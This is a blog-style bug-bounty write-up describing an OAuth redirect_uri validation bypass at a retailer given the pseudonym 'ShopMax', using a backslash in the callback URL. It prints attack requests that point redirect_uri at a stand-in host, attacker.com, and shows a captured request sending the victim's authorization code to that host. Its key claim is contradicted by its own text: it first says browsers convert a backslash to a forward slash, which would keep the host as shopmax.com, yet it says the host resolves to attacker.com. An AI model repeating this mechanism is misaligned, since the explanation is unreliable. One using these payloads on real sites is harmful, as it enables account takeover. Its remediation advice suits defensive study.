---
title: How a Single “Backslash” Smashed Through a Global Retailer’s OAuth Implementation
tags:
- Cybersecurity
- Security
- Bug Bounty
- Bug Bounty Tips
- Pentesting
published: '2026-06-17'
free: true
freedium_url: https://freedium-mirror.cfd/https://medium.com/@21bec131/how-a-single-backslash-smashed-through-a-global-retailers-oauth-implementation-9a3ae0c0a53f
source_url: https://medium.com/@21bec131/how-a-single-backslash-smashed-through-a-global-retailers-oauth-implementation-9a3ae0c0a53f
---

# How a Single “Backslash” Smashed Through a Global Retailer’s OAuth Implementation

*Published Jun 17, 2026 · Free: Yes*

OAuth 2.0 is the backbone of modern web authentication. It's the magic infrastructure that lets you click _"Sign in with Google"_ or _"Log in with Apple"_ instead of creating your 400th unique password.

Because OAuth handles critical user sessions, developers are told to lock down their configurations — specifically the **Redirect URI**. This is the strict whitelist of URLs where the OAuth provider is allowed to send the secret authentication code after a user successfully logs in. If an attacker can manipulate this URI, they can hijack the account.

This is the story of how a multi-billion-dollar e-commerce giant — let's call them **ShopMax** — had their entire OAuth implementation shattered because their URL validation logic couldn't handle a single, misplaced backslash (\).

The result? A complete account takeover vulnerability and a **$9,000 bug bounty reward**.

### The Target: The OAuth Flow

ShopMax used a centralized identity provider (`auth.shopmax.com`) to log users into their main store, their mobile app, and their regional subdomains (like `uk.shopmax.com`).

When you clicked "Log In" on the main site, your browser initiated an OAuth authorization request that looked like this:

HTTP

```bash
GET /oauth/authorize?client_id=shopmax_main_app&redirect_uri=https://www.shopmax.com/auth/callback&response_type=code&scope=profile+email HTTP/1.1
Host: auth.shopmax.com
```

When the user enters their credentials, the server generates a one-time authorization `code` and redirects the user's browser back to the specified `redirect_uri`:

HTTP

```bash
HTTP/1.1 302 Found
Location: https://www.shopmax.com/auth/callback?code=spl_A8f92jK1sL0p3...
```

The application backend then takes that `code`, exchanges it for a session token, and logs the user in.

### The Footprint: Probing the Whitelist Parser

If I could change the `redirect_uri` parameter to point to my own server (`attacker.com`), the OAuth server would send the secret login `code` to me instead.

I started by trying an open redirect attack:

HTTP

```bash
GET /oauth/authorize?client_id=shopmax_main_app&redirect_uri=https://attacker.com/...
```

**Result:** `400 Bad Request - Redirect URI not whitelisted.`

The server was clearly validating the domain. I tried variations to trick the parser:

- `[https://www.shopmax.com.attacker.com](https://www.shopmax.com.attacker.com)` (Blocked)
- `[https://attacker.com?foo=www.shopmax.com](https://attacker.com?foo=www.shopmax.com)` (Blocked)
- `[https://www.shopmax.com@attacker.com](https://www.shopmax.com@attacker.com)` (Blocked)

The regex validation was robust. It required the domain to explicitly start with or match `[https://www.shopmax.com/](https://www.shopmax.com/)` or its official subdomains.

Or so it seemed.

### The Twist: Browser vs. Server Interpretation

URLs look simple, but browsers and backends interpret them using entirely different parsing libraries. This variance is where structural vulnerabilities thrive.

In the official URL specification (RFC 3986), a forward slash (/) is the standard path separator. A backslash (\) is technically an invalid character in the authority component of a URL.

However, modern web browsers (like Chrome, Edge, and Safari) are built to be incredibly forgiving of human typos. If you type `[https://example.com](https://example.com)\path` into Chrome, the browser automatically converts the backslash to a forward slash (`[https://example.com/path](https://example.com/path)`) before sending the request.

But how do backend programming languages handle a backslash?

I modified the OAuth request in Burp Suite, appending an attacker-controlled domain separated only by a backslash:

HTTP

```bash
GET /oauth/authorize?client_id=shopmax_main_app&redirect_uri=https://www.shopmax.com\attacker.com/auth/callback HTTP/1.1
Host: auth.shopmax.com
```

I hit send, braced for another `400 Bad Request`.

Instead, the server processed it perfectly and rendered the login page. **The validation was bypassed.**

### The Exploit: The Account Takeover Chain

Why did this work? The backend validation engine (likely a regex or a flawed string-matching function) saw `[https://www.shopmax.com](https://www.shopmax.com)\` and treated the backslash as a string character or a non-separator. It checked if the string _started_ with `[https://www.shopmax.com](https://www.shopmax.com)`, saw that it did, and approved the request.

However, look at what happens when the user logs in and the server generates the redirection header:

HTTP

```bash
HTTP/1.1 302 Found
Location: https://www.shopmax.com\attacker.com/auth/callback?code=spl_A8f92jK1sL0p3...
```

When this `Location` header hit the victim's browser, the browser's built-in URL normalization kicked in. The browser saw `[https://www.shopmax.com](https://www.shopmax.com)\attacker.com` and interpreted the backslash as a delimiter indicating a username/password or a flawed host setup, ultimately resolving the destination domain as `attacker.com`.

The victim's browser silently navigated straight to my malicious server:

HTTP

```vbnet
GET /auth/callback?code=spl_A8f92jK1sL0p3... HTTP/1.1
Host: attacker.com
```

I had successfully captured the victim's secret OAuth authorization code on my external server. Because the authorization code was still perfectly valid, my server could immediately send that code back to the real `shopmax.com` backend, exchange it, and gain full access to the victim's account—complete with saved credit cards, addresses, and order history.

No user interaction was required other than the victim clicking a single, legitimate-looking ShopMax login link.

### The Remediation and Payout

I simulated the full attack chain using two of my own test accounts to confirm the account takeover was seamless, packaged the HTTP requests into a report, and submitted it via Bugcrowd.

- **Submission:** 2:15 AM
- **Triaged as P1 (Critical):** 9:40 AM
- **Fix Validated:** 4:00 PM
- **Bounty Awarded:** **$9,000**

ShopMax fixed the issue by scrapping their custom string-matching logic and replacing it with a hardened, native URL parsing library that explicitly treats backslashes as invalid characters or correctly normalizes them _before_ performing the whitelist validation.

### Key Lessons

- **For Developers:** Never rely on simple substring matching (`startsWith` or `indexOf`) or loose regex to validate URLs. Use built-in, language-standard URL objects (like `new URL()` in Node/Java) to explicitly extract the `.host` property, and validate _only_ that property against your whitelist.
- **For Bug Hunters:** Parser differentials are an absolute goldmine. Whenever an application passes a URL, a file path, or an input string through multiple layers of an architecture, look for characters (like \, `%00`, ;, or #) that mean one thing to the validator and another thing to the interpreter.

𝒯𝒶𝓃𝓋𝒾 ♡